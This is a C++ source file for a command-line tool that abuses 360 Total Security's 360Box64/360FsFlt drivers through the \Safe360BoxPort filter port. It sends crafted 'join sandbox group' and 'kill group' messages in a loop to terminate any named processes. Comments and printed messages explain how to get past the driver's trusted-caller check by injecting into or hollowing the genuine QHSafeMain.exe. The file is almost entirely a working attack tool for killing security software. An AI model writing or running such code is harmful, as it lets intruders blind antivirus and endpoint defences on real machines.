#include <Windows.h>
#include <TlHelp32.h>

#include "terminator.hpp"
#include <vector>
#include <string>
#include <algorithm>
#include <unordered_set>
#include <cctype>
#include <cstdio>

// 360 Total Security 11.0 pair: 360Box64_win10.sys + 360FsFlt_win10.sys (BYOTC).
// Filter port \Safe360BoxPort, plain messages (#pragma pack(1)):
//   1) Join sandbox group - 24 bytes:
//      { u32 command=0x13, u32 reserved=0, u64 process_id (target),
//        u32 flags=1, u32 group_id=0x42594F54 ('BYOT' LE, lab constant) }
//   2) Kill the group     - 16 bytes:
//      { u32 command=0x31, u32 reserved=0, u32 group_id, u32 flags=1 }
// The driver checks the CALLER: direct connect from an untrusted process fails
// (0x80070005); the genuine QHSafeMain.exe (with retained creator handles)
// passes. So this tool should be run INSIDE QHSafeMain.exe (injection/hollowing);
// it still attempts anyway in case the port is open.
// Verified against: https://gist.github.com/xusheng6/2e0bb4e3cd00f4869d4ebe7aebe896cb
//                   https://github.com/magicsword-io/LOLDrivers/issues/441

namespace {
    constexpr const wchar_t* PORT_NAME = L"\\Safe360BoxPort";
    constexpr const wchar_t* TRUSTED_IMAGE = L"QHSafeMain.exe";
    constexpr DWORD CMD_SET_PROCESS_FLAGS = 0x13;
    constexpr DWORD CMD_KILL_GROUP = 0x31;
    constexpr DWORD LAB_GROUP_ID = 0x42594F54; // 'BYOT' little-endian

    typedef NTSTATUS (WINAPI *FnFilterConnect)(const wchar_t*, DWORD, const void*, DWORD, const void*, HANDLE*);
    typedef NTSTATUS (WINAPI *FnFilterSend)(HANDLE, const void*, DWORD, void*, DWORD, DWORD*);

#pragma pack(push, 1)
    struct SetProcessFlagsMessage {
        DWORD command;
        DWORD reserved;
        ULONGLONG processId;
        DWORD flags;
        DWORD groupId;
    };
    struct KillGroupMessage {
        DWORD command;
        DWORD reserved;
        DWORD groupId;
        DWORD flags;
    };
#pragma pack(pop)
    static_assert(sizeof(SetProcessFlagsMessage) == 24, "SetProcessFlagsMessage must be 24 bytes");
    static_assert(sizeof(KillGroupMessage) == 16, "KillGroupMessage must be 16 bytes");

    std::string ToLower(std::string s) {
        std::transform(s.begin(), s.end(), s.begin(),
            [](unsigned char c) { return std::tolower(c); });
        return s;
    }
}

std::vector<DWORD> Terminator::GetProcessPids(const std::vector<std::string>& names) {
    std::vector<DWORD> result;
    if (names.empty()) return result;

    std::unordered_set<std::string> nameSet;
    for (const auto& n : names) {
        nameSet.insert(ToLower(n));
    }

    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) {
        return result;
    }

    PROCESSENTRY32 pe32{};
    pe32.dwSize = sizeof(PROCESSENTRY32);

    if (Process32First(hSnapshot, &pe32)) {
        do {
            std::string exeName;
#ifdef UNICODE
            int sizeNeeded = WideCharToMultiByte(CP_UTF8, 0, pe32.szExeFile, -1, nullptr, 0, nullptr, nullptr);
            if (sizeNeeded > 0) {
                exeName.resize(sizeNeeded - 1);
                WideCharToMultiByte(CP_UTF8, 0, pe32.szExeFile, -1, &exeName[0], sizeNeeded, nullptr, nullptr);
            }
#else
            exeName = pe32.szExeFile;
#endif
            if (nameSet.find(ToLower(exeName)) != nameSet.end()) {
                result.push_back(pe32.th32ProcessID);
            }
        } while (Process32Next(hSnapshot, &pe32));
    }
    CloseHandle(hSnapshot);
    return result;
}

void Terminator::ProcessKill(const std::vector<std::string>& processNames) {
    if (processNames.empty()) return;

    HMODULE hFlt = LoadLibraryW(L"fltlib.dll");
    if (!hFlt) {
        printf("[-] Failed to load fltlib.dll. Error: %lu\n", GetLastError());
        return;
    }
    #pragma GCC diagnostic push
    #pragma GCC diagnostic ignored "-Wcast-function-type"
    auto pConnect = (FnFilterConnect)GetProcAddress(hFlt, "FilterConnectCommunicationPort");
    #pragma GCC diagnostic push
    #pragma GCC diagnostic ignored "-Wcast-function-type"
    auto pSend = (FnFilterSend)GetProcAddress(hFlt, "FilterSendMessage");
    #pragma GCC diagnostic pop
    if (!pConnect || !pSend) {
        printf("[-] fltlib.dll exports not found. Error: %lu\n", GetLastError());
        return;
    }

    HANDLE hPort = INVALID_HANDLE_VALUE;
    NTSTATUS hr = pConnect(PORT_NAME, 0, nullptr, 0, nullptr, &hPort);
    if (hr != 0 || hPort == INVALID_HANDLE_VALUE) {
        printf("[-] FilterConnectCommunicationPort(%ls) failed. Status: 0x%08lX\n",
               PORT_NAME, (unsigned long)hr);
        if ((unsigned long)hr == 0x80070005ul) {
            printf("[-] Access denied: caller is not the trusted client (genuine QHSafeMain.exe).\n");
            printf("[-] Run this tool inside QHSafeMain.exe (injection/hollowing of the genuine client).\n");
        }
        return;
    }
    printf("[+] Connected to %ls. Monitoring for processes...\n", PORT_NAME);

    while (true) {
        const std::vector<DWORD> pids = GetProcessPids(processNames);
        for (DWORD pid : pids) {
            DWORD bytesReturned = 0;

            SetProcessFlagsMessage join;
            memset(&join, 0, sizeof(join));
            join.command = CMD_SET_PROCESS_FLAGS;
            join.reserved = 0;
            join.processId = (ULONGLONG)pid;
            join.flags = 1;
            join.groupId = LAB_GROUP_ID;
            printf("[*] Joining sandbox group 0x%08lX with PID %lu (command 0x%02X)...\n",
                   (unsigned long)LAB_GROUP_ID, pid, (unsigned)CMD_SET_PROCESS_FLAGS);
            hr = pSend(hPort, &join, sizeof(join), nullptr, 0, &bytesReturned);
            if (hr != 0) {
                printf("[-] FilterSendMessage(0x13) failed for PID %lu. Status: 0x%08lX\n",
                       pid, (unsigned long)hr);
                continue;
            }

            KillGroupMessage kill;
            memset(&kill, 0, sizeof(kill));
            kill.command = CMD_KILL_GROUP;
            kill.reserved = 0;
            kill.groupId = LAB_GROUP_ID;
            kill.flags = 1;
            hr = pSend(hPort, &kill, sizeof(kill), nullptr, 0, &bytesReturned);
            if (hr != 0) {
                printf("[-] FilterSendMessage(0x31) failed. Status: 0x%08lX\n", (unsigned long)hr);
            } else {
                printf("[+] Success! Group-kill sent; PID %lu should be terminated.\n", pid);
            }
        }
        Sleep(300);
    }
}

int main(int argc, char* argv[]) {
    if (argc < 3) {
        printf("Usage: %s -proc <process_name1> [process_name2] ...\n", argv[0]);
        return 1;
    }

    if (std::string(argv[1]) != "-proc") {
        printf("Unknown command: %s\n", argv[1]);
        return 1;
    }

    std::vector<std::string> processNames;
    for (int i = 2; i < argc; ++i) {
        processNames.emplace_back(argv[i]);
    }

    // BYOTC: 360Box64 trusts the genuine QHSafeMain.exe (image + creator handles).
    wchar_t image[MAX_PATH] = {0};
    if (GetModuleFileNameW(nullptr, image, MAX_PATH) > 0) {
        const wchar_t* base = wcsrchr(image, L'\\');
        base = base ? base + 1 : image;
        if (_wcsicmp(base, TRUSTED_IMAGE) != 0) {
            printf("[+] Caller image is %ls, not %ls.\n", base, TRUSTED_IMAGE);
            printf("[+] 360Box64 verifies the caller is the genuine QHSafeMain.exe (direct connect from an untrusted process is denied).\n");
            printf("[+] To use this BYOTC, run this tool inside QHSafeMain.exe (DLL injection/hollowing of the genuine client).\n");
            printf("[*] Attempting anyway (the port may be open)...\n");
        }
    }

    Terminator terminator;
    terminator.ProcessKill(processNames);
    return 0;
}
